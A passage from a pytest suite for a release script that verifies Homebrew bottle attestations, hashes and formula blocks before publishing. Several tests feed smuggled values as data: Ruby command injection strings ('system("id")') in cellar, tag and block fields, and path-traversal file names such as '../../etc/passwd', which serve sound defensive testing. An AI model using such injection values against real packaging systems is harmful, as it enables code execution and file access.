        calls.append(argv)
        if argv[:2] == ["git", "rev-parse"]:
            return completed(argv, TAG_SHA + "\n")
        if argv[:3] == ["gh", "run", "list"]:
            return completed(argv, json.dumps(runs))
        if argv[:3] == ["gh", "run", "watch"]:
            return completed(argv)
        if argv[:3] == ["gh", "run", "view"]:
            return completed(argv, view or run_view_json())
        if argv[:3] == ["gh", "run", "download"]:
            dest = Path(argv[argv.index("-D") + 1])
            document = doc or bottle_json(release, cut)
            name = f"sudo-secretspec--{cut.version}.bottle.json"
            (dest / name).write_text(json.dumps(document), encoding="utf-8")
            if source is not None:
                (dest / "source.sha256").write_text(source + "\n", encoding="utf-8")
            for entry in document.values():
                for spec in entry["bottle"]["tags"].values():
                    if (
                        spec["filename"] not in ("", ".", "..")
                        and "/" not in (spec["filename"])
                    ):
                        (dest / spec["filename"]).write_bytes(tarball)
        if argv[:3] == ["gh", "release", "download"]:
            dest = Path(argv[argv.index("-D") + 1])
            (dest / argv[argv.index("--pattern") + 1]).write_bytes(asset)
        if (
            argv[:3] == ["gh", "attestation", "verify"]
            and attest_rc
            and argv[3].endswith(attest_fail_suffix)
        ):
            raise subprocess.CalledProcessError(
                attest_rc, argv, output="", stderr="no attestations found"
            )
        return completed(argv)

    monkeypatch.setattr(release, "run", fake_run)
    mock_poll_clock(monkeypatch, release)
    return calls


def test_fetch_bottle_finds_the_tag_run_by_head_sha_and_downloads_its_json(
    monkeypatch, release, cut, tmp_path
):
    calls = fake_bottle_run(
        monkeypatch,
        release,
        cut,
        runs=[
            {"databaseId": 4, "headSha": "c" * 40},
            {"databaseId": 8, "headSha": TAG_SHA},
        ],
    )
    jsons = release.fetch_bottle(cut, tmp_path, dry_run=False)
    assert [path.name for path in jsons] == [
        f"sudo-secretspec--{cut.version}.bottle.json"
    ]
    assert calls[0] == ["git", "rev-parse", f"{cut.tag}^{{commit}}"]
    lookup = next(argv for argv in calls if argv[:3] == ["gh", "run", "list"])
    assert lookup[3:11] == [
        "-R",
        release.FORK_REPO,
        "--branch",
        cut.tag,
        "--workflow",
        "sudo-release.yml",
        "--event",
        "push",
    ]
    assert not any(argv[:3] == ["gh", "run", "watch"] for argv in calls)
    view = next(argv for argv in calls if argv[:3] == ["gh", "run", "view"])
    assert view[3] == "8"
    download = next(argv for argv in calls if argv[:3] == ["gh", "run", "download"])
    assert download[:4] == ["gh", "run", "download", "8"]
    assert download[download.index("-n") + 1] == "sudo-secretspec-bottle"


def test_fetch_bottle_verifies_the_json_and_tarball_attestations_against_the_tag(
    monkeypatch, release, cut, tmp_path
):
    calls = fake_bottle_run(
        monkeypatch, release, cut, runs=[{"databaseId": 8, "headSha": TAG_SHA}]
    )
    release.fetch_bottle(cut, tmp_path, dry_run=False)
    verifies = [argv for argv in calls if argv[:3] == ["gh", "attestation", "verify"]]
    tarball = tmp_path / f"sudo-secretspec-{cut.version}.arm64_tahoe.bottle.tar.gz"
    json_file = tmp_path / f"sudo-secretspec--{cut.version}.bottle.json"

    def expected(path):
        return [
            "gh",
            "attestation",
            "verify",
            str(path),
            "--repo",
            "frdminc/sudo-secretspec",
            "--cert-identity",
            (
                "https://github.com/frdminc/sudo-secretspec/.github/workflows/"
                f"sudo-release.yml@refs/tags/{cut.tag}"
            ),
            "--source-ref",
            f"refs/tags/{cut.tag}",
            "--source-digest",
            TAG_SHA,
            "--deny-self-hosted-runners",
        ]

    # The JSON first: it is verified before it is parsed. source.sha256 is
    # verified too, and before it is read: it is the digest the "CI built this
    # source" invariant rests on, and it used to arrive with no provenance at
    # all from the job that runs every build.rs in Cargo.lock (adversary N6a).
    source = tmp_path / release.SOURCE_SHA_FILE
    assert verifies == [expected(json_file), expected(tarball), expected(source)]
    assert not any("--signer-workflow" in argv for argv in verifies)
    # Verified after the download, before the source-archive comparison.
    names = [argv[:3] for argv in calls]
    assert names.index(["gh", "run", "download"]) < names.index(
        ["gh", "attestation", "verify"]
    )


@pytest.mark.parametrize("suffix", [".bottle.json", ".bottle.tar.gz"])
def test_fetch_bottle_refuses_a_file_without_a_valid_attestation(
    monkeypatch, release, cut, tmp_path, suffix
):
    fake_bottle_run(
        monkeypatch,
        release,
        cut,
        runs=[{"databaseId": 8, "headSha": TAG_SHA}],
        attest_rc=1,
        attest_fail_suffix=suffix,
    )
    with pytest.raises(
        release.ReleaseError, match="build provenance check failed"
    ) as r:
        release.fetch_bottle(cut, tmp_path, dry_run=False)
    assert suffix in str(r.value)


def test_fetch_bottle_does_not_parse_a_json_that_failed_its_attestation(
    monkeypatch, release, cut, tmp_path
):
    # An unattested JSON that is also malformed must fail on the attestation, not
    # on parsing: nothing reads its content before the signature is checked.
    calls = fake_bottle_run(
        monkeypatch,
        release,
        cut,
        runs=[{"databaseId": 8, "headSha": TAG_SHA}],
        doc=bottle_json(release, cut, cellar='x", system("id"), "'),
        attest_rc=1,
        attest_fail_suffix=".bottle.json",
    )
    with pytest.raises(release.ReleaseError, match="build provenance check failed"):
        release.fetch_bottle(cut, tmp_path, dry_run=False)
    assert len([a for a in calls if a[:3] == ["gh", "attestation", "verify"]]) == 1


def test_fetch_bottle_refuses_a_tarball_without_a_valid_attestation(
    monkeypatch, release, cut, tmp_path
):
    fake_bottle_run(
        monkeypatch,
        release,
        cut,
        runs=[{"databaseId": 8, "headSha": TAG_SHA}],
        attest_rc=1,
    )
    with pytest.raises(release.ReleaseError) as refusal:
        release.fetch_bottle(cut, tmp_path, dry_run=False)
    message = str(refusal.value)
    assert "build provenance check failed" in message
    assert f"refs/tags/{cut.tag}" in message
    assert TAG_SHA in message
    assert "no attestations found" in message
    assert "--build-from-source" in message


def test_fetch_bottle_does_not_attest_a_tarball_that_failed_its_sha_check(
    monkeypatch, release, cut, tmp_path
):
    calls = fake_bottle_run(
        monkeypatch,
        release,
        cut,
        runs=[{"databaseId": 8, "headSha": TAG_SHA}],
        tarball=b"tampered",
    )
    with pytest.raises(release.ReleaseError):
        release.fetch_bottle(cut, tmp_path, dry_run=False)
    verified = [a[3] for a in calls if a[:3] == ["gh", "attestation", "verify"]]
    assert [Path(path).suffix for path in verified] == [".json"]


def test_fetch_bottle_names_the_fallback_when_the_run_is_red(
    monkeypatch, release, cut, tmp_path
):
    fake_bottle_run(
        monkeypatch,
        release,
        cut,
        runs=[{"databaseId": 8, "headSha": TAG_SHA}],
        view=run_view_json({"bottle": "failure"}),
    )
    with pytest.raises(release.ReleaseError, match="--build-from-source") as raised:
        release.fetch_bottle(cut, tmp_path, dry_run=False)
    assert "actions/runs/8" in str(raised.value)
    assert "'bottle' concluded 'failure'" in str(raised.value)


def test_fetch_bottle_ignores_a_red_linux_job(monkeypatch, release, cut, tmp_path):
    # The two deliverables are independent: a Linux artifact failure must not
    # stop a bottle that built, attested and published from being verified.
    fake_bottle_run(
        monkeypatch,
        release,
        cut,
        runs=[{"databaseId": 8, "headSha": TAG_SHA}],
        view=run_view_json({"linux-artifact": "failure", "publish-linux": "skipped"}),
    )
    assert release.fetch_bottle(cut, tmp_path, dry_run=False)


def test_fetch_bottle_names_the_fallback_when_no_run_appears(
    monkeypatch, release, cut, tmp_path
):
    fake_bottle_run(monkeypatch, release, cut, runs=[])
    with pytest.raises(release.ReleaseError, match="--build-from-source"):
        release.fetch_bottle(cut, tmp_path, dry_run=False)


def test_fetch_bottle_refuses_a_bottle_that_points_at_another_release(
    monkeypatch, release, cut, tmp_path
):
    other = bottle_json(release, cut, root_url="https://example.com/elsewhere")
    fake_bottle_run(
        monkeypatch,
        release,
        cut,
        runs=[{"databaseId": 8, "headSha": TAG_SHA}],
        doc=other,
    )
    with pytest.raises(release.ReleaseError, match="wrong root_url"):
        release.fetch_bottle(cut, tmp_path, dry_run=False)


def test_find_run_refuses_when_more_than_one_push_run_matches(
    monkeypatch, release, cut, tmp_path
):
    # A re-pushed tag or a second run for one commit: guessing "the newest" could
    # watch and trust a run that did not build the bottle.
    fake_bottle_run(
        monkeypatch,
        release,
        cut,
        runs=[
            {"databaseId": 9, "headSha": TAG_SHA},
            {"databaseId": 8, "headSha": TAG_SHA},
        ],
    )
    with pytest.raises(release.ReleaseError, match="refusing to guess") as raised:
        release.fetch_bottle(cut, tmp_path, dry_run=False)
    assert "--build-from-source" in str(raised.value)
    with pytest.raises(release.ReleaseError, match="9, 8"):
        release.find_run(cut.tag, TAG_SHA, workflow="sudo-release.yml")


def test_find_run_without_a_workflow_keeps_the_newest_match(monkeypatch, release, cut):
    # ci_gate's ci/run branch can legitimately hold two runs for one overlay.
    fake_bottle_run(
        monkeypatch,
        release,
        cut,
        runs=[
            {"databaseId": 9, "headSha": TAG_SHA},
            {"databaseId": 8, "headSha": TAG_SHA},
        ],
    )
    assert release.find_run("ci/run/x", TAG_SHA) == 9


def test_fetch_bottle_refuses_a_tarball_that_does_not_match_its_json(
    monkeypatch, release, cut, tmp_path
):
    fake_bottle_run(
        monkeypatch,
        release,
        cut,
        runs=[{"databaseId": 8, "headSha": TAG_SHA}],
        tarball=b"swapped",
    )
    with pytest.raises(release.ReleaseError, match="does not hash to the sha256"):
        release.fetch_bottle(cut, tmp_path, dry_run=False)


@pytest.mark.parametrize(
    ("overrides", "message"),
    [
        ({"name": "someone/else/sudo-secretspec"}, "exactly one entry"),
        ({"pkg_version": "0.19.1-sudo.1"}, "not 0.21.1-sudo"),
        ({"filename": "../escape.bottle.tar.gz"}, "unsafe bottle file name"),
        ({"filename": "sub/dir.bottle.tar.gz"}, "unsafe bottle file name"),
        ({"filename": "back\\slash.bottle.tar.gz"}, "unsafe bottle file name"),
        ({"filename": ".."}, "unsafe bottle file name"),
        ({"formula_name": "other"}, "formula is 'other'"),
        ({"path": "Library/Taps/x/y/Formula/z.rb"}, "formula path"),
        ({"path": "../../etc/passwd"}, "formula path"),
        ({"cellar": 'x", system("id"), "'}, "unexpected cellar"),
        ({"cellar": "/tmp/Cellar"}, "unexpected cellar"),
        ({"cellar": None}, "unexpected cellar"),
        ({"rebuild": -1}, "rebuild -1"),
        ({"rebuild": True}, "rebuild True"),
        ({"rebuild": "1"}, "rebuild '1'"),
        ({"rebuild": 1.0}, "rebuild 1.0"),
        ({"tag": 'arm64_tahoe": "x", system("id"), "y'}, "unexpected bottle tag"),
        ({"tag": "ARM64"}, "unexpected bottle tag"),
        ({"tag": "arm64_tahoe\n"}, "unexpected bottle tag"),
        ({"sha": "A" * 64}, "64 lowercase hex"),
        ({"sha": "a" * 63}, "64 lowercase hex"),
        ({"sha": "a" * 64 + "\n"}, "64 lowercase hex"),
    ],
)
def test_fetch_bottle_refuses_a_json_describing_something_else(
    monkeypatch, release, cut, tmp_path, overrides, message
):
    fake_bottle_run(
        monkeypatch,
        release,
        cut,
        runs=[{"databaseId": 8, "headSha": TAG_SHA}],
        doc=bottle_json(release, cut, **overrides),
    )
    with pytest.raises(release.ReleaseError, match=message):
        release.fetch_bottle(cut, tmp_path, dry_run=False)


def test_fetch_bottle_refuses_a_second_entry_in_the_json(
    monkeypatch, release, cut, tmp_path
):
    doc = bottle_json(release, cut)
    doc.update(bottle_json(release, cut, name="x/y/other"))
    fake_bottle_run(
        monkeypatch, release, cut, runs=[{"databaseId": 8, "headSha": TAG_SHA}], doc=doc
    )
    with pytest.raises(release.ReleaseError, match="exactly one entry"):
        release.fetch_bottle(cut, tmp_path, dry_run=False)


def test_fetch_bottle_refuses_a_ci_build_of_another_source_archive(
    monkeypatch, release, cut, tmp_path
):
    fake_bottle_run(
        monkeypatch,
        release,
        cut,
        runs=[{"databaseId": 8, "headSha": TAG_SHA}],
        source="6" * 64,
    )
    with pytest.raises(release.ReleaseError, match="different source archive") as seen:
        release.fetch_bottle(cut, tmp_path, dry_run=False)
    # The integrity refusal must still tell the operator what to do (a false
    # flag here would pass it through bare: adversary X1, twelfth review).
    assert release.BOTTLE_FALLBACK_HINT in str(seen.value)
    assert seen.value.self_sufficient is True


def test_fetch_bottle_refuses_an_artifact_without_the_source_hash(
    monkeypatch, release, cut, tmp_path
):
    fake_bottle_run(
        monkeypatch,
        release,
        cut,
        runs=[{"databaseId": 8, "headSha": TAG_SHA}],
        source=None,
    )
    with pytest.raises(release.ReleaseError, match="lacks source.sha256"):
        release.fetch_bottle(cut, tmp_path, dry_run=False)


def write_bottle_json(release, cut, tmp_path) -> Path:
    path = tmp_path / f"sudo-secretspec--{cut.version}.bottle.json"
    path.write_text(json.dumps(bottle_json(release, cut)), encoding="utf-8")
    return path


def test_verify_release_assets_accepts_an_asset_matching_the_json(
    monkeypatch, release, cut, tmp_path
):
    calls = fake_bottle_run(monkeypatch, release, cut, runs=[])
    path = write_bottle_json(release, cut, tmp_path)
    release.verify_release_assets(cut, [path], dry_run=False)
    download = next(a for a in calls if a[:3] == ["gh", "release", "download"])
    assert download[3:6] == [cut.tag, "-R", release.FORK_REPO]
    assert download[download.index("--pattern") + 1] == (
        f"sudo-secretspec-{cut.version}.arm64_tahoe.bottle.tar.gz"
    )


def test_verify_release_assets_refuses_a_replaced_asset(
    monkeypatch, release, cut, tmp_path
):
    fake_bottle_run(monkeypatch, release, cut, runs=[], asset=b"replaced")
    path = write_bottle_json(release, cut, tmp_path)
    with pytest.raises(release.ReleaseError, match="the tap was not touched"):
        release.verify_release_assets(cut, [path], dry_run=False)


def test_verify_release_assets_names_a_missing_asset(
    monkeypatch, release, cut, tmp_path
):
    def fake_run(argv, **kwargs):
        raise subprocess.CalledProcessError(1, argv, "", "no assets match")

    monkeypatch.setattr(release, "run", fake_run)
    path = write_bottle_json(release, cut, tmp_path)
    with pytest.raises(release.ReleaseError, match="cannot download release asset"):
        release.verify_release_assets(cut, [path], dry_run=False)


def test_merge_bottle_pushes_nothing_when_the_release_asset_differs(
    monkeypatch, release, cut, tmp_path
):
    calls = fake_bottle_run(monkeypatch, release, cut, runs=[], asset=b"replaced")
    path = write_bottle_json(release, cut, tmp_path)
    with pytest.raises(release.ReleaseError):
        release.merge_bottle(cut, tmp_path / "clone", [path], dry_run=False)
    assert not any(a[:2] in (["git", "push"], ["brew", "bottle"]) for a in calls)


def merged_block(release, cut, *, cellar="cellar: :any, ", extra="", sha=BOTTLE_SHA):
    """The `bottle do` block `brew bottle --merge --write` writes for bottle_json."""
    return (
        "  bottle do\n"
        f'    root_url "https://github.com/{release.FORK_REPO}/releases/download/{cut.tag}"\n'
        f'{extra}    sha256 {cellar}arm64_tahoe: "{sha}"\n'
        "  end\n"
    )


def merge_with_written_block(monkeypatch, release, cut, tmp_path, written):
    """Run merge_bottle with `brew bottle --merge` writing `written`; return calls."""
    checkout = tmp_path / "brew-tap"
    clone = tmp_path / "clone"
    for tap in (checkout, clone):
        (tap / "Formula").mkdir(parents=True)
        (tap / "Formula/sudo-secretspec.rb").write_text(f'url "{cut.tag}"\n')
    jsons = [write_bottle_json(release, cut, tmp_path)]
    calls = []

    def fake_run(argv, *, cwd=None, env=None, **kwargs):
        calls.append((argv, cwd))
        if argv[:3] == ["gh", "release", "download"]:
            asset = Path(argv[argv.index("-D") + 1]) / argv[argv.index("--pattern") + 1]
            asset.write_bytes(BOTTLE_BYTES)
        if argv[:2] == ["brew", "--repository"]:
            return completed(argv, f"{checkout}\n")
        if argv[:3] == ["brew", "bottle", "--merge"]:
            (checkout / "Formula/sudo-secretspec.rb").write_text(
                f'url "{cut.tag}"\n' + written
            )
        return completed(argv)

    monkeypatch.setattr(release, "run", fake_run)
    try:
        release.merge_bottle(cut, clone, jsons, dry_run=False)
    except release.ReleaseError as error:
        return calls, error, checkout
    return calls, None, checkout


def test_merge_bottle_accepts_homebrews_column_padding_and_default_cellars(
    monkeypatch, release, cut, tmp_path
):
    # Homebrew omits `cellar:` for its default cellars and pads the columns.
    path = tmp_path / "x"
    path.mkdir()
    doc = bottle_json(release, cut, cellar="/opt/homebrew/Cellar", rebuild=2)
    (path / "j.json").write_text(json.dumps(doc), encoding="utf-8")
    lines = release.bottle_block_lines(cut, [path / "j.json"])
    assert lines[2:4] == ["rebuild 2", f'sha256 arm64_tahoe: "{BOTTLE_SHA}"']
    written = (
        f'  bottle do\n    root_url "https://github.com/frdminc/sudo-secretspec/'
        f'releases/download/{cut.tag}"\n    rebuild 2\n'
        f'    sha256 arm64_tahoe:   "{BOTTLE_SHA}"\n  end\n'
    )
    assert release.written_bottle_block(written) == lines


@pytest.mark.parametrize(
    "written",
    [
        # The N1 payload: Ruby smuggled through the cellar string.
        'cellar: "x\\", system(\\"id\\"), \\"", ',
        # A different cellar than the validated JSON names.
        "cellar: :any_skip_relocation, ",
        "",
    ],
)
def test_merge_bottle_commits_nothing_when_the_written_block_differs(
    monkeypatch, release, cut, tmp_path, written
):
    calls, error, checkout = merge_with_written_block(
        monkeypatch, release, cut, tmp_path, merged_block(release, cut, cellar=written)
    )
    assert error is not None and "differs from the one the validated" in str(error)
    argvs = [argv for argv, _cwd in calls]
    assert not any(
        a[:2] in (["git", "add"], ["git", "commit"], ["git", "push"]) for a in argvs
    )
    assert not any(a[:3] == ["git", "push", "origin"] for a in argvs)
    # Homebrew's checkout is put back even though the merge was refused.
    assert (["git", "checkout", "--", "Formula/sudo-secretspec.rb"], checkout) in calls
    assert (
        not (tmp_path / "clone" / "Formula/sudo-secretspec.rb")
        .read_text()
        .count("bottle do")
    )


@pytest.mark.parametrize(
    "block",
    [
        # An extra statement inside the block.
        lambda r, c: merged_block(r, c, extra='    system "id"\n'),
        # A second bottle block.
        lambda r, c: merged_block(r, c) + merged_block(r, c),
        # A different digest than the one the JSON, and so the tarball, has.
        lambda r, c: merged_block(r, c, sha="b" * 64),
    ],
)
def test_merge_bottle_refuses_an_altered_block_shape(
    monkeypatch, release, cut, tmp_path, block
):
    calls, error, _checkout = merge_with_written_block(
        monkeypatch, release, cut, tmp_path, block(release, cut)
    )
    assert error is not None
    assert not any(argv[:2] == ["git", "push"] for argv, _cwd in calls)
    assert not any(argv[:2] == ["git", "commit"] for argv, _cwd in calls)


def test_merge_bottle_writes_the_block_and_pushes_the_tap_clone(
    monkeypatch, release, cut, tmp_path
):
    checkout = tmp_path / "brew-tap"
    clone = tmp_path / "clone"
    for tap in (checkout, clone):
        (tap / "Formula").mkdir(parents=True)
        (tap / "Formula/sudo-secretspec.rb").write_text(f'url "{cut.tag}"\n')
    jsons = [write_bottle_json(release, cut, tmp_path)]
    calls = []

    def fake_run(argv, *, cwd=None, env=None, **kwargs):
        calls.append((argv, cwd))
        if argv[:3] == ["gh", "release", "download"]:
            asset = Path(argv[argv.index("-D") + 1]) / argv[argv.index("--pattern") + 1]
            asset.write_bytes(BOTTLE_BYTES)
        if argv[:2] == ["brew", "--repository"]:
            return completed(argv, f"{checkout}\n")
        if argv[:3] == ["brew", "bottle", "--merge"]:
            assert env == release.BREW_ENV
            (checkout / "Formula/sudo-secretspec.rb").write_text(
                f'url "{cut.tag}"\n' + merged_block(release, cut)
            )
        return completed(argv)

    monkeypatch.setattr(release, "run", fake_run)
    release.merge_bottle(cut, clone, jsons, dry_run=False)
    argvs = [argv for argv, _cwd in calls]
    merge = ["brew", "bottle", "--merge", "--write", "--no-commit", str(jsons[0])]
    assert merge in argvs
    assert "bottle do" in (clone / "Formula/sudo-secretspec.rb").read_text()
    # Homebrew's checkout is put back so the next refresh fast-forwards it.
    assert (["git", "checkout", "--", "Formula/sudo-secretspec.rb"], checkout) in calls
    assert (["git", "push", "origin", "HEAD"], clone) in calls
    assert argvs.index(merge) < argvs.index(["git", "push", "origin", "HEAD"])
    # The published asset is compared before the tap is touched.
    download = next(a for a in argvs if a[:3] == ["gh", "release", "download"])
    assert argvs.index(download) < argvs.index(merge)


def test_merge_bottle_refuses_a_formula_that_gained_no_bottle_block(
    monkeypatch, release, cut, tmp_path
):
    checkout = tmp_path / "brew-tap"
    (checkout / "Formula").mkdir(parents=True)
    (checkout / "Formula/sudo-secretspec.rb").write_text(f'url "{cut.tag}"\n')

    def fake_run(argv, **kwargs):
        return completed(
            argv, f"{checkout}\n" if argv[:2] == ["brew", "--repository"] else ""
        )

    monkeypatch.setattr(release, "run", fake_run)
    with pytest.raises(release.ReleaseError, match="--build-from-source"):
        release.merge_bottle(cut, tmp_path / "clone", [], dry_run=False)


def test_install_pours_the_bottle_and_never_builds_from_source(
    monkeypatch, release, cut
):
    calls = []

    def fake_run(argv, **kwargs):
        calls.append((argv, kwargs))
        return completed(argv, "/opt/homebrew/opt/sudo-secretspec\n")

    monkeypatch.setattr(release, "run", fake_run)
    release.brew_install_and_test(
        installer=Path("/test/installer"),
        version="2.0",
        build_from_source=False,
        dry_run=False,
    )
    assert ["/test/installer", "2.0"] in [a for a, _ in calls]
    assert "--build-from-source" not in " ".join(" ".join(a) for a, _k in calls)
    assert calls[0][1]["env"]["HOMEBREW_NO_INSTALL_FROM_API"] == "1"
    assert any(a[:2] == ["brew", "test"] for a, _k in calls)


def test_checked_installer_refusal_preserves_its_diagnostic(monkeypatch, release):
    def fake_run(argv, **kwargs):
        if argv[0] == "/test/installer":
            assert kwargs["capture"] is False
            return completed(argv, returncode=3)
        return completed(argv)

    monkeypatch.setattr(release, "run", fake_run)
    with pytest.raises(release.ReleaseError, match="exited with status 3") as error:
        release.brew_install_and_test(
            installer=Path("/test/installer"),
            version="2.0",
            build_from_source=False,
            dry_run=False,
        )
    message = str(error.value)
    assert "packaging/homebrew/install-or-upgrade.sh 2.0" in message
    assert "--build-from-source" not in message


def test_build_from_source_compiles_through_bg_from_home(monkeypatch, release):
    calls = []

    def fake_run(argv, **kwargs):
        calls.append((argv, kwargs))
        return completed(argv, "/opt/homebrew/opt/sudo-secretspec\n")

    monkeypatch.setattr(release, "run", fake_run)
    release.brew_install_and_test(
        installer=Path("/test/installer"),
        version="2.0",
        build_from_source=True,
        dry_run=True,
    )
    argv, kwargs = calls[0]
    assert argv[0].endswith("ops/site-private-djbclark/bin/bgrun")
    assert argv[1:] == ["/test/installer", "--build-from-source", "2.0"]
    # bg refuses a build whose cwd is a CI-first repo; brew never reads this one.
    assert kwargs["cwd"] == Path.home()
    assert kwargs["env"]["HOMEBREW_MAKE_JOBS"] == "1"


@pytest.mark.parametrize("where", ["preflight", "inside_the_guarded_block"])
def test_a_pre_publication_failure_does_not_claim_the_release_is_published(
    monkeypatch, release, cut, where
):
    """RESUME_BY_HAND_HINT is a factual claim and a directive -- "the tag and
    Release are already published, do not re-run `just release`". The justfile's
    RESUME RULES make the pre- and post-publication cases opposite: before the
    tag, "fix, then re-run"; after it, "do NOT re-run".

    A blanket `except OSError` in `__main__` appended the hint to everything,
    so `git`, `cargo` or `gh` missing from PATH in preflight -- or a mistyped
    `--notes-file` -- told the operator not to re-run when re-running was the
    only correct action. Reproduced verbatim by the reviewer against a copy of
    the script under an empty PATH (adversary F1, 2026-10-23).
    """

    def missing_git(*_a, **_k):
        raise FileNotFoundError(2, "No such file or directory", "git")

    monkeypatch.setattr(release, "run", lambda argv, **kwargs: completed(argv))
    if where == "preflight":
        # The reported scenario: PATH without git/cargo/gh, nothing published.
        monkeypatch.setattr(release, "preflight", missing_git)
    else:
        # The case that actually pins the guard: inside the block `main`
        # wraps, but before the push sets `state.tag_pushed`. Without this
        # case the test passes even with the scoping removed, because
        # `preflight` runs outside the guarded block entirely -- a test true
        # for the wrong reason, which is the trap this whole review chain
        # keeps finding (mutation M9, 2026-10-23).
        monkeypatch.setattr(release, "preflight", lambda _release, **kwargs: None)
        monkeypatch.setattr(release, "create_tag_and_release", missing_git)

    with pytest.raises(FileNotFoundError) as caught:
        release.main(["--version", cut.version, "--skip-tests"])
    assert release.RESUME_BY_HAND_HINT not in str(caught.value)


@pytest.mark.parametrize(
    "error",
    [
        OSError("disk gone"),
        ValueError("Expecting value: line 1 column 1 (char 0)"),
        RuntimeError("nobody enumerated this one"),
    ],
    ids=["oserror", "valueerror", "runtimeerror"],
)
def test_any_post_publication_failure_names_the_resume_path(
    monkeypatch, release, cut, error
):
    """Once the tag is pushed the release cannot be re-run, so every failure
    from there on has to carry the resume path -- whatever its type.

    The ValueError case is not hypothetical: `verify_readback` calls
    `json.loads` three times with no handler on the stack, and a `gh` that
    exits 0 with non-JSON raises `JSONDecodeError`, a ValueError. The handler
    this replaced caught only OSError while its comment claimed to catch
    everything nobody enumerated (adversary F3, 2026-10-23).
    """

    # Fully published: tag pushed AND the Release created, which is what
    # RESUME_BY_HAND_HINT claims. The tag-pushed-only case is its own test.
    _published(monkeypatch, release)

    def boom(**_kwargs):
        raise error

    monkeypatch.setattr(release, "brew_install_and_test", boom)
    with pytest.raises(release.ReleaseError) as caught:
        release.main(["--version", cut.version, "--skip-tests"])
    message = str(caught.value)
    assert release.RESUME_BY_HAND_HINT in message
    assert str(error) in message
    # The type, too: __main__ turns this into a string-valued SystemExit,
    # which CPython prints with no traceback and no type name, so the message
    # is all the operator gets (adversary F2, 2026-10-23).
    assert type(error).__name__ in message, message


def _published(monkeypatch, release, *, release_created=True, release_published=None):
    """Stub everything up to the post-publication path, leaving the release
    "published" exactly as far as the caller asks.

    `tag_pushed`, `release_created`, and `release_published` are set separately
    because `create_tag_and_release` pushes the tag and creates a draft Release
    before `publish_release` finalizes it, and the resume hint distinguishes
    each state.
    """
    if release_published is None:
        release_published = release_created

    def publish(_release, _notes, state, **_kwargs):
        state.tag_pushed = True
        state.release_created = release_created
        state.release_published = release_published

    monkeypatch.setattr(release, "preflight", lambda _release, **kwargs: None)
    monkeypatch.setattr(release, "run", lambda argv, **kwargs: completed(argv))
    monkeypatch.setattr(release, "create_tag_and_release", publish)
    monkeypatch.setattr(release, "fetch_bottle", lambda *a, **k: [])
    monkeypatch.setattr(release, "fetch_linux", lambda *a, **k: [])
    monkeypatch.setattr(release, "wait_for_deb_publish", lambda *a, **k: {})
    monkeypatch.setattr(release, "wait_for_bottle_publish", lambda *a, **k: None)
    monkeypatch.setattr(release, "publish_release", lambda *a, **k: None)
    monkeypatch.setattr(release, "verify_published_linux_assets", lambda *a, **k: None)
    monkeypatch.setattr(release, "verify_published_deb_assets", lambda *a, **k: None)
    monkeypatch.setattr(release, "verify_remote_tag_signature", lambda *a, **k: None)
    monkeypatch.setattr(release, "verify_published_release", lambda *a, **k: None)
    monkeypatch.setattr(release, "update_formula_commit", lambda *a, **k: None)
    monkeypatch.setattr(release, "sync_tap", lambda *a, **k: None)
    monkeypatch.setattr(release, "merge_bottle", lambda *a, **k: None)
    monkeypatch.setattr(release, "brew_refresh", lambda *a, **k: Path("/tap"))
    monkeypatch.setattr(release, "write_tagged_installer", lambda *a, **k: None)


# How many `ReleaseError`/`_require` calls declare themselves self-sufficient.
# Pinned as a number on purpose, so that adding or removing one is a visible
# diff in review rather than something the derived check absorbs silently.
SELF_SUFFICIENT_SITES = 18


def _release_error_calls(release):
    """Every `ReleaseError(...)`/`_require(...)` call in release.py, as
    (line, message expressions, declares self-sufficient, inside _require,
    is a _require call)."""
    tree = ast.parse(RELEASE_PY.read_text(encoding="utf-8"))
    # Only the module-level `_require` is exempt: a nested `def _require` must
    # not exempt itself (adversary N10, eleventh review, 2026-10-23).
    inside_require = {
        inner.lineno
        for fn in tree.body
        if isinstance(fn, ast.FunctionDef) and fn.name == "_require"
        for inner in ast.walk(fn)
        # `ast.arguments` and similar helper nodes carry no position.
        if hasattr(inner, "lineno")
    }
    calls = []
    for node in ast.walk(tree):
        if not isinstance(node, ast.Call):
            continue
        called = (
            node.func.id
            if isinstance(node.func, ast.Name)
            else getattr(node.func, "attr", "")
        )
        if called not in {"ReleaseError", "_require"}:
            continue
        # Positional args AND keyword values, because a hint passed as
        # `message=...` is as real as one passed positionally (adversary A10).
        expressions = list(node.args) + [
            keyword.value
            for keyword in node.keywords
            if keyword.arg != "self_sufficient"
        ]
        # Anything but the literal `False` declares: a computed flag
        # (`bool(1)`, a module constant) is a false flag the count cannot see
        # (adversary B1/B2). `**kwargs` can smuggle the flag in unseen (B3).
        declares = False
        odd = []
        for keyword in node.keywords:
            if keyword.arg is None:
                odd.append("**kwargs")
            elif keyword.arg == "self_sufficient":
                literal = isinstance(keyword.value, ast.Constant) and isinstance(
                    keyword.value.value, bool
                )
                if not literal:
                    odd.append("computed self_sufficient")
                declares = declares or not (literal and keyword.value.value is False)
        calls.append(
            (
                node.lineno,
                expressions,
                declares,
                node.lineno in inside_require,
                called == "_require",
                odd,
            )
        )
    return calls


def _release_error_aliases():
    """Lines where `ReleaseError` or `_require` is subclassed or aliased: a
    subclass defaulting the flag to True, or `_Fail = ReleaseError`, builds
    errors the call scan never sees (adversary B5/N6/N7)."""
    tree = ast.parse(RELEASE_PY.read_text(encoding="utf-8"))
    watched = {"ReleaseError", "_require"}

    def names_watched(expression):
        return expression is not None and any(
            (isinstance(inner, ast.Name) and inner.id in watched)
            or (isinstance(inner, ast.Attribute) and inner.attr in watched)
            for inner in ast.walk(expression)
        )

    lines = []
    for node in ast.walk(tree):
        if isinstance(node, ast.ClassDef):
            # Any base that mentions the class, however it is spelled
            # (`sys.modules[__name__].ReleaseError`: adversary X11).
            if any(names_watched(base) for base in node.bases):
                lines.append(node.lineno)
        elif (
            isinstance(node, ast.Assign | ast.AnnAssign)
            and names_watched(node.value)
            and not (
                isinstance(node.value, ast.Call)
                and getattr(node.value.func, "id", "") in watched
            )
        ):
            # `_Fail = ReleaseError`, `_Fail: type = ...`; binding the RESULT of
            # `ReleaseError(...)` to a local is not an alias (adversary W8).
            lines.append(node.lineno)
        elif isinstance(node, ast.Call):
            callee = getattr(node.func, "id", getattr(node.func, "attr", ""))
            # `partial(ReleaseError, ...)` and `type("X", (ReleaseError,), {})`
            # build errors through a name the call scan does not know (X6b, X7).
            if callee in {"partial", "type"} and any(
                names_watched(arg) for arg in node.args
            ):
                lines.append(node.lineno)
            # The flag keyword belongs to a DIRECT `ReleaseError(`/`_require(`
            # call, which the call scan audits; on any other callee
